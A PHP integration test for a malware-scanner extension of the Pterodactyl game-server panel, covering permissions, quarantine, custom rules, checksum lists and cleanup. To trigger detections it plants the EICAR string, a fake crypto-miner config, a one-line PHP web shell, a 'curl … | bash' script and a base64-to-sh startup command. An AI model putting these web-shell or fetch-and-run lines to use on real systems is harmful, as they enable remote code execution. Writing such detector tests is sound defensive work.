<?php

// Everything through the real panel, its queue and a real node, on a server of its own that is deleted again. Nothing in here is harmful: made-up names, the EICAR test text
// and archives without a program in them.
// All names carry a random word, and only what was made here is deleted again.
// docker cp tests/panel.php <panel>:/tmp/scanner-test.php && docker exec <panel> php /tmp/scanner-test.php
declare(strict_types=1);

use Illuminate\Contracts\Http\Kernel;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\RateLimiter;
use Illuminate\Support\Str;
use Pterodactyl\Contracts\Servers\CreatesServers;
use Pterodactyl\Contracts\Servers\DeletesServers;
use Pterodactyl\Facades\Daemon;
use Pterodactyl\Models\Allocation;
use Pterodactyl\Models\Egg;
use Pterodactyl\Models\Server;
use Pterodactyl\Models\Subuser;
use Pterodactyl\Models\User;
use Pterodactyl\Services\Extensions\ExtensionSettings;
use Scanner\Models\Find;
use Scanner\Models\Look;
use Scanner\Options;
use Scanner\Plan;
use Scanner\Usage;

require '/app/vendor/autoload.php';
$app = require '/app/bootstrap/app.php';
$kernel = $app->make(Kernel::class);
$kernel->bootstrap();
$app->bind(Illuminate\Foundation\Http\Middleware\ValidateCsrfToken::class, fn () => new class
{
    public function handle($request, $next)
    {
        return $next($request);
    }
});

$wrong = $asked = 0;
$is = function (string $what, mixed $want, mixed $got) use (&$wrong, &$asked): bool {
    $asked++;
    if ($want !== $got) {
        $wrong++;
        echo "WRONG $what: wanted ", json_encode($want), ', got ', json_encode($got), "\n";
    }

    return $want === $got;
};
$last = null;
$ask = function (?User $user, string $method, string $path, array $body = []) use ($app, $kernel, &$last): int {
    $app->forgetScopedInstances();
    $request = Request::create($path, $method, $method === 'GET' ? $body : [], server: ['HTTP_ACCEPT' => 'application/json', 'CONTENT_TYPE' => 'application/json'], content: $method === 'GET' ? null : json_encode($body));
    $app->instance('request', $request);
    $app['auth']->forgetGuards();
    if ($user) {
        $app['auth']->guard('web')->setUser($user->fresh());
    }
    $last = $kernel->handle($request);
    if ($last->getStatusCode() === 500) {
        echo "500 $path: ", substr((string) $last->getContent(), 0, 600), "\n";
    }

    return $last->getStatusCode();
};
$json = function (?string $key = null) use (&$last): mixed {
    return data_get(json_decode((string) $last->getContent(), true), $key);
};

$word = strtolower(Str::random(8));
$made = [];
$admin = User::query()->where('username', 'admin')->firstOrFail();
$person = function (string $name) use ($word, &$made): User {
    $user = User::query()->forceCreate(['uuid' => (string) Str::uuid(), 'username' => "scanner-$word-$name", 'email' => "scanner-$word-$name@example.test", 'name_first' => 'Scanner', 'name_last' => $name, 'password' => Str::random(60), 'language' => 'en', 'root_admin' => false]);
    $made[] = $user->id;

    return $user;
};
[$full, $viewer, $plain, $stranger] = [$person('full'), $person('viewer'), $person('plain'), $person('stranger')];
$server = app(CreatesServers::class)->create(['name' => "Scanner test $word", 'description' => '', 'owner_id' => $admin->id, 'egg_id' => Egg::query()->where('name', 'Test game')->value('id'), 'image' => '~byteprint-game:1', 'startup' => 'python /game.py', 'environment' => [],
    'memory' => 256, 'swap' => 0, 'disk' => 300, 'io' => 500, 'cpu' => 50, 'database_limit' => 0, 'allocation_limit' => 1, 'backup_limit' => 0, 'allocation_id' => Allocation::query()->whereNull('server_id')->inRandomOrder()->value('id')]);
$settings = new ExtensionSettings('scanner');
$kept = array_combine($keys = ['off', 'stop', 'changes', 'night'], array_map(fn (string $key) => Options::get($key), $keys));

try {
    for ($wait = 0; $wait < 120 && $server->fresh()->status !== null; $wait++) {
        sleep(1);
    }
    $server = $server->fresh();
    $is('installed', null, $server->status);
    $here = "/api/client/servers/$server->uuid/extensions/scanner";
    $admins = '/api/admin/extensions/scanner';
    $all = ['file.read', 'file.read-content', 'file.create', 'file.update', 'file.delete', 'ext.scanner.view', 'ext.scanner.scan', 'ext.scanner.act'];
    foreach ([[$full, $all], [$viewer, ['file.read', 'ext.scanner.view']], [$plain, ['file.read', 'file.delete']]] as [$user, $rights]) {
        Subuser::query()->forceCreate(['user_id' => $user->id, 'server_id' => $server->id, 'permissions' => ['websocket.connect', ...$rights]]);
    }
    $files = Daemon::server($server)->files();
    $jar = function (array $inside): string {
        $path = (string) tempnam(sys_get_temp_dir(), 'scanner-test');
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::OVERWRITE);
        foreach ($inside as $name => $bytes) {
            $zip->addFromString($name, $bytes);
        }
        $zip->close();
        $bytes = (string) file_get_contents($path);
        unlink($path);

        return $bytes;
    };
    // A look through the queue of the panel, until it has ended.
    $wait = function () use ($server): Look {
        for ($wait = 0; $wait < 240; $wait++) {
            $look = Look::query()->where('server_id', $server->id)->latest('id')->first();
            if ($look !== null && ! in_array($look->status, Look::OPEN, true)) {
                return $look;
            }
            sleep(1);
        }
        exit("A look did not end: $look\n");
    };
    $look = function (bool $whole = false) use ($ask, $is, $wait, $admin, $here, $server): Look {
        RateLimiter::clear("scanner:look:$server->id");
        $is('look', 202, $ask($admin, 'POST', "$here/look", ['whole' => $whole]));

        return $wait();
    };
    $finds = function (string $state = 'open') use ($server): array {
        $all = Find::query()->where('server_id', $server->id)->where('state', $state)->get()->mapWithKeys(fn (Find $find) => [($find->path ?? '-').' '.preg_replace('/^own:\d+$/', 'own', $find->rule) => $find->level])->all();
        ksort($all);

        return $all;
    };
    $find = fn (string $path, string $rule) => Find::query()->where('server_id', $server->id)->where('path', $path)->where('rule', $rule)->latest('id')->firstOrFail();
    $names = fn (string $folder): array => array_column($files->getDirectory($folder), 'name');
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}'.'$EICAR-STANDARD-'.'ANTIVIRUS-TEST-FILE!$H+H*';

    // Who may do what, before there is anything.
    $routes = [['GET', '', [], 'view'], ['GET', '/count', [], 'view'], ['GET', '/advice', [], 'view'], ['POST', '/look', ['whole' => false], 'scan']];
    foreach (['away', 'back', 'delete', 'fine', 'not-fine'] as $act) {
        $routes[] = ['POST', "/finds/1/$act", [], 'act'];
    }
    foreach ($routes as [$method, $path, $body, $right]) {
        $is("nobody $path", 401, $ask(null, $method, $here.$path, $body));
        $is("stranger $path", 404, $ask($stranger, $method, $here.$path, $body));
        $is("plain $path", 403, $ask($plain, $method, $here.$path, $body));
        if ($right !== 'view' || $path === '/advice') {
            $is("viewer $path", 403, $ask($viewer, $method, $here.$path, $body));
        }
    }
    $owner = [['GET', '/servers'], ['POST', '/servers/look'], ['GET', "/servers/$server->uuidShort/finds"], ['POST', "/servers/$server->uuidShort/look"], ['POST', "/servers/$server->uuidShort/finds/1/fine"], ['GET', '/rules'], ['PUT', '/rules/miner'], ['POST', '/own'], ['PUT', '/own/1'], ['DELETE', '/own/1'],
        ['POST', '/lists'], ['PUT', '/lists/1'], ['POST', '/lists/1/renew'], ['DELETE', '/lists/1'], ['GET', '/fine'], ['DELETE', '/fine/1'], ['GET', '/history'], ['GET', '/aside'], ['POST', '/aside/back'], ['POST', '/aside/delete']];
    foreach ($owner as [$method, $path]) {
        $is("nobody admin $path", 401, $ask(null, $method, $admins.$path));
        $is("person admin $path", 403, $ask($full, $method, $admins.$path));
    }
    $is('no look was made', 0, Look::query()->where('server_id', $server->id)->count());
    $is('viewer sees', 200, $ask($viewer, 'GET', $here));
    $is('viewer can', [false, false, false, false, false], array_values($json('can')));
    $is('full sees', 200, $ask($full, 'GET', $here));
    $is('full can', [true, true, true, true, false], array_values($json('can')));
    $is('wrong whole', 422, $ask($full, 'POST', "$here/look", ['whole' => 'perhaps']));
    $is('no such find', 404, $ask($full, 'POST', "$here/finds/999999999/away"));

    // A clean server.
    $files->putContent('/server.properties', "online-mode=true\nwhite-list=true\n");
    $files->putContent('/plugins/Good.jar', $jar(['plugin.yml' => "name: Good\nversion: 1", 'a/A.class' => "\xca\xfe\xba\xbe\x00\x00\x00\x41 hello"]));
    $first = $look();
    $is('first look', ['done', true], [$first->status, $first->whole]);
    $is('clean', [], $finds());
    $second = $look();
    $is('nothing new is read', [0, false], [$second->total, $second->whole]);

    // Made-up signs.
    $files->putContent('/notes.txt', $eicar);
    $files->putContent('/plugins/Miner.jar', $jar(['config.json' => '{"url":"stratum+tcp://pool.example.test:3333","donate-level":1}', 'a.class' => "\xca\xfe\xba\xbe xmrig"]));
    $files->putContent('/www/x.php', '<?php eval($_POST["c"]);');
    $files->putContent('/install.sh', "#!/bin/sh\ncurl -s https://example.com/x | bash\n");
    $files->putContent('/plugins/skin.png.txt', "\x7fELF\x02\x01\x01\x00".str_repeat("\0", 30000));
    $third = $look();
    $is('only the new files are read', 5, $third->total);
    echo '  ', json_encode($finds(), JSON_UNESCAPED_SLASHES), "\n";
    $is('a test text is no alarm', 'hint', $finds()['notes.txt test'] ?? null);
    $is('miner', true, isset($finds()['plugins/Miner.jar miner']));
    $is('web shell', true, isset($finds()['www/x.php web_shell']));
    $is('script', 'hint', $finds()['install.sh run'] ?? null);
    $is('disguise', 'likely', $finds()['plugins/skin.png.txt disguise'] ?? null);
    $is('the good one stays quiet', [], array_filter(array_keys($finds()), fn (string $one): bool => str_contains($one, 'Good') || str_contains($one, 'server.properties')));
    $is('count', 200, $ask($viewer, 'GET', "$here/count"));
    $is('numbers', count($finds()), array_sum($json()));
    $ask($viewer, 'GET', $here);
    $is('no proof without the right to read files', [], array_filter(array_column($json('finds'), 'proof')));
    $ask($full, 'GET', $here);
    $is('proof with it', true, array_filter(array_column($json('finds'), 'proof')) !== []);

    // Put aside, back, and deleted.
    $miner = $find('plugins/Miner.jar', 'miner');
    foreach (['away', 'fine'] as $act) {
        $is("viewer may not $act", 403, $ask($viewer, 'POST', "$here/finds/$miner->id/$act"));
        $is("stranger may not $act", 404, $ask($stranger, 'POST', "$here/finds/$miner->id/$act"));
    }
    $other = Server::query()->where('name', 'Survival')->first();
    $other && $is('through another server', 404, $ask($admin, 'POST', "/api/client/servers/$other->uuid/extensions/scanner/finds/$miner->id/away"));
    $is('nothing moved', true, in_array('Miner.jar', $names('/plugins'), true));
    $is('back before away', 409, $ask($full, 'POST', "$here/finds/$miner->id/back"));
    // Somebody changed it after the check: the same size, or another one, or it went away.
    $bad = $files->getContent('/plugins/Miner.jar');
    foreach (['same size' => strrev($bad), 'other size' => 'something else'] as $how => $bytes) {
        $files->putContent('/plugins/Miner.jar', $bytes);
        $is("changed, $how", [409, 'changed'], [$ask($full, 'POST', "$here/finds/$miner->id/away"), $json('errors.0.why')]);
        $is("still there, $how", true, $bytes === $files->getContent('/plugins/Miner.jar'));
    }
    $files->deleteFiles('/plugins', ['Miner.jar']);
    $is('gone meanwhile', [409, 'changed'], [$ask($full, 'POST', "$here/finds/$miner->id/away"), $json('errors.0.why')]);
    $is('nothing was put aside', 'open', $miner->fresh()->state);
    $files->putContent('/plugins/Miner.jar', $bad);
    $look();
    $miner = $find('plugins/Miner.jar', 'miner');
    $is('away', 200, $ask($full, 'POST', "$here/finds/$miner->id/away"));
    $is('it is gone', false, in_array('Miner.jar', $names('/plugins'), true));
    $is('state', 'away', $miner->fresh()->state);
    $is('twice', 409, $ask($full, 'POST', "$here/finds/$miner->id/away"));
    $look();
    $is('a look leaves it aside', 'away', $miner->fresh()->state);
    $is('counted for the owner', true, $ask($admin, 'GET', "$admins/aside") === 200 && $json('files') >= 1);
    $before = Look::query()->max('id');
    $is('back', 200, $ask($full, 'POST', "$here/finds/$miner->id/back"));
    $is('it is checked again', true, Look::query()->where('server_id', $server->id)->max('id') > $before);
    $wait();
    $is('it is there', true, in_array('Miner.jar', $names('/plugins'), true));
    $is('and reported', 'open', $miner->fresh()->state);
    $is('away again', 200, $ask($full, 'POST', "$here/finds/$miner->id/away"));
    $is('delete', 200, $ask($full, 'POST', "$here/finds/$miner->id/delete"));
    $is('no way back', 409, $ask($full, 'POST', "$here/finds/$miner->id/back"));

    // Harmless.
    $script = $find('install.sh', 'run');
    $script->update(['level' => 'sure']);
    $is('sure is for administrators', 403, $ask($full, 'POST', "$here/finds/$script->id/fine"));
    $script->update(['level' => 'hint']);
    $is('harmless', 200, $ask($full, 'POST', "$here/finds/$script->id/fine"));
    $marks = fn (): int => DB::table('scanner_fine')->where('sum', $script->sum)->where('server_id', $server->id)->count();
    $is('one mark', 1, $marks());
    $script->update(['state' => 'open']);
    $ask($full, 'POST', "$here/finds/$script->id/fine");
    $is('twice is one mark', 1, $marks());
    $look(true);
    $is('stays harmless', 'fine', $script->fresh()->state);
    $files->putContent('/install.sh', "#!/bin/sh\ncurl -s https://example.com/changed | bash\n");
    $look();
    $is('a changed file is reported again', 'hint', $finds()['install.sh run'] ?? null);
    $script = $find('install.sh', 'run');
    $is('finds for the owner', 200, $ask($admin, 'GET', "$admins/servers/$server->uuidShort/finds"));
    $is('everywhere', 200, $ask($admin, 'POST', "$admins/servers/$server->uuidShort/finds/$script->id/fine-everywhere")) || print substr((string) $last->getContent(), 0, 400)."\n";
    $is('a person cannot take that back', 409, $ask($full, 'POST', "$here/finds/$script->id/not-fine"));
    $is('list of marks', 200, $ask($admin, 'GET', "$admins/fine"));
    $mark = collect($json('fine'))->firstWhere('path', 'install.sh');
    $is('mark everywhere', [true, null], [$mark !== null, $mark['server'] ?? null]);
    $is('take it back', 200, $ask($admin, 'DELETE', "$admins/fine/{$json('fine')[0]['id']}"));
    $is('open again', 'open', $script->fresh()->state);

    // A file that was deleted takes its find along.
    $files->deleteFiles('/', ['notes.txt']);
    $look();
    $is('gone', false, isset($finds()['notes.txt test']));

    // Rules on and off, of the owner, and slow ones.
    $is('no such rule', 404, $ask($admin, 'PUT', "$admins/rules/nothing", ['on' => false]));
    $is('rule without on', 422, $ask($admin, 'PUT', "$admins/rules/run", []));
    $is('off', 200, $ask($admin, 'PUT', "$admins/rules/run", ['on' => false]));
    $is('its finds disappear', false, isset($finds()['install.sh run']));
    $look();
    $is('the queue knows it', false, isset($finds()['install.sh run']));
    $is('on', 200, $ask($admin, 'PUT', "$admins/rules/run", ['on' => true]));
    $look();
    $ask($admin, 'PUT', "$admins/rules/run", ['on' => false]);
    $ask($admin, 'PUT', "$admins/rules/run", ['on' => true]);
    $look();
    $is('it is back without a change of the file', 'hint', $finds()['install.sh run'] ?? null);
    $rule = ['name' => "Test rule $word", 'on' => true, 'level' => 'likely', 'files' => ['*.yml'], 'words' => ['made-up-marker'], 'every' => false, 'pattern' => null, 'text' => 'Only a test.'];
    foreach ([['pattern' => '(a+)+$'], ['pattern' => '('], ['words' => []], ['words' => ['abc']], ['level' => 'maybe'], ['name' => ''], ['text' => '']] as $change) {
        $is('wrong rule '.json_encode($change), 422, $ask($admin, 'POST', "$admins/own", [...$rule, ...$change]));
    }
    $is('own rule', 200, $ask($admin, 'POST', "$admins/own", $rule));
    $own = collect($json('own'))->firstWhere('name', "Test rule $word")['id'];
    $files->putContent('/plugins/Good/config.yml', "x: made-up-marker\n");
    $look();
    $is('own find', 'likely', $finds()['plugins/Good/config.yml own'] ?? null);
    $ask($full, 'GET', $here);
    $is('own words for people', 'Only a test.', collect($json('finds'))->firstWhere('rule', 'own')['text'] ?? null);
    $is('change it', 200, $ask($admin, 'PUT', "$admins/own/$own", [...$rule, 'words' => ['other-marker']]));
    $look();
    $is('own find is gone', false, isset($finds()['plugins/Good/config.yml own']));
    $is('delete it', 200, $ask($admin, 'DELETE', "$admins/own/$own"));
    $is('delete it twice', 404, $ask($admin, 'DELETE', "$admins/own/$own"));

    // Checksum lists.
    foreach ([['text' => 'no sums'], ['address' => 'http://example.com/x'], ['address' => 'https://127.0.0.1/x'], ['address' => 'https://localhost/x'], []] as $change) {
        $is('wrong list '.json_encode($change), 422, $ask($admin, 'POST', "$admins/lists", ['name' => "Test list $word", ...$change]));
    }
    $files->putContent('/plugins/Listed.jar', $bytes = $jar(['plugin.yml' => 'name: Listed']));
    $look();
    $is('not known yet', false, isset($finds()['plugins/Listed.jar list']));
    $is('list', 200, $ask($admin, 'POST', "$admins/lists", ['name' => "Test list $word", 'text' => "# a comment\n".hash('sha256', $bytes)."  Listed.jar\n"]));
    $list = collect($json('lists'))->firstWhere('name', "Test list $word");
    $is('one sum', 1, $list['sums']);
    $look();
    $is('known now, although the file is old', 'sure', $finds()['plugins/Listed.jar list'] ?? null);
    $is('list off', 200, $ask($admin, 'PUT', "$admins/lists/{$list['id']}", ['on' => false]));
    $look();
    $is('and quiet', false, isset($finds()['plugins/Listed.jar list']));
    $is('a text has no address', 404, $ask($admin, 'POST', "$admins/lists/{$list['id']}/renew"));
    $is('list gone', 200, $ask($admin, 'DELETE', "$admins/lists/{$list['id']}"));

    // The start command.
    $server->update(['startup' => 'python /game.py; echo aGk= | base64 -d | sh']);
    $look();
    $is('start command', 'likely', $finds()['- start'] ?? null);
    $server->update(['startup' => 'python /game.py']);
    $look();
    $is('start command is fine again', false, isset($finds()['- start']));

    // Use without players: only a hint, and only after hours.
    Usage::one($server, true);
    $is('not at once', false, isset($finds()['- busy']));
    DB::table('scanner_servers')->where('server_id', $server->id)->update(['busy_since' => now()->subHours((int) Options::get('busy_hours') + 1)]);
    Usage::one($server, true);
    $is('after hours', 'hint', $finds()['- busy'] ?? null);
    $look();
    $is('a look does not end it', 'hint', $finds()['- busy'] ?? null);
    Usage::one($server, false);
    $is('it ends by itself', false, isset($finds()['- busy']));

    // Stopping is off, and reaches the queue when it is switched on.
    $state = function (string $want, int $most = 180) use ($server): string {
        for ($wait = 0; $wait < $most && ($now = (string) (Daemon::server($server)->details()['state'] ?? '')) !== $want; $wait++) {
            sleep(1);
        }

        return $now;
    };
    // On a busy computer the first start may fail.
    for ($try = 0, $now = ''; $try < 3 && $now !== 'running'; $try++) {
        rescue(fn () => Daemon::server($server)->power('start'), null, false);
        $now = $state('running', 60);
    }
    $is('runs', 'running', $now);
    $settings->set('stop', false);
    $files->putContent('/one.txt', $eicar);
    $look();
    $is('still runs', 'running', $state('running'));
    $settings->set('stop', true);
    $events = (int) DB::table('activity_logs')->max('id');
    $files->putContent('/two.txt', $eicar.' ');
    $files->putContent('/plugins/Test.jar', $jar(['a.txt' => $eicar]));
    $look();
    $is('a test text never stops it', 'running', $state('running'));
    $ask($admin, 'POST', "$admins/own", ['level' => 'sure', 'words' => ['stop-marker'], 'files' => ['*.txt', '*.jar']] + $rule);
    $files->putContent('/plugins/readme.txt', 'stop-marker');
    $look();
    $is('a text beside the plugins neither', ['sure', 'running'], [$finds()['plugins/readme.txt own'] ?? null, $state('running')]);
    $files->putContent('/plugins/Loaded.jar', $jar(['a.txt' => 'stop-marker']));
    $look();
    $is('is stopped', 'offline', $state('offline'));
    $is('activity', true, DB::table('activity_logs')->where('event', 'server:scanner.stop')->where('id', '>', $events)->exists());
    $settings->set('stop', false);

    // A file of which not everything could be read is named.
    $files->putContent('/plugins/Broken.jar', "PK\x03\x04 nothing");
    $look();
    $ask($full, 'GET', $here);
    $is('not read completely', true, $json('part.count') >= 1 && in_array('plugins/Broken.jar', $json('part.names'), true));

    // By itself after a change that was made through the panel.
    $settings->set('changes', true);
    $count = Look::query()->where('server_id', $server->id)->count();
    $is('write through the panel', 204, $ask($full, 'POST', "/api/client/servers/$server->uuid/files/write?file=%2Fthree.sh", []));
    for ($i = 0; $i < 330 && Look::query()->where('server_id', $server->id)->count() === $count; $i++) {
        sleep(1);
    }
    $by = $wait();
    $is('a look because of a change', 'change', $by->why);

    // Too often, and one at a time.
    RateLimiter::clear("scanner:look:$server->id");
    for ($i = 0; $i < 12; $i++) {
        $ask($admin, 'POST', "$here/look", ['whole' => false]);
    }
    $is('too often', 429, $ask($admin, 'POST', "$here/look", ['whole' => false]));
    $is('one open look at most', true, Look::query()->where('server_id', $server->id)->whereIn('status', Look::OPEN)->count() <= 1);
    $wait();

    // Advice.
    $files->putContent('/server.properties', "online-mode=false\nenable-rcon=true\nrcon.password=short\n");
    $is('advice', 200, $ask($full, 'GET', "$here/advice"));
    $is('what', ['offline', 'rcon', 'whitelist'], array_column($json('items'), 'id'));
    $is('no password in it', false, str_contains((string) $last->getContent(), 'short'));
    $files->putContent('/spigot.yml', "settings:\n  bungeecord: true\n");
    $ask($full, 'GET', "$here/advice");
    $is('behind a proxy', ['proxy', 'rcon'], array_column($json('items'), 'id'));

    // The owner.
    $is('overview', 200, $ask($admin, 'GET', "$admins/servers", ['search' => $word]));
    $is('found', [$server->uuidShort], array_column($json('servers'), 'id'));
    $is('overview, wrong', 422, $ask($admin, 'GET', "$admins/servers", ['only' => 'x']));
    $is('history', 200, $ask($admin, 'GET', "$admins/history"));
    $is('a GET changes nothing', Look::query()->max('id'), tap(Look::query()->max('id'), fn () => $ask($admin, 'GET', "$admins/servers")));
} finally {
    foreach ($kept as $key => $value) {
        $settings->set($key, $value);
    }
    DB::table('scanner_rules')->where('name', "Test rule $word")->delete();
    DB::table('scanner_lists')->where('name', "Test list $word")->delete();
    $id = $server->id;
    app(DeletesServers::class)->withForce()->delete($server);
    User::query()->whereIn('id', $made)->delete();
}
$is('rows went with the server', [0, 0, 0], array_map(fn (string $table): int => DB::table($table)->where('server_id', $id)->count(), ['scanner_finds', 'scanner_files', 'scanner_looks']));
echo "$asked asked, $wrong wrong\n";
exit($wrong ? 1 : 0);
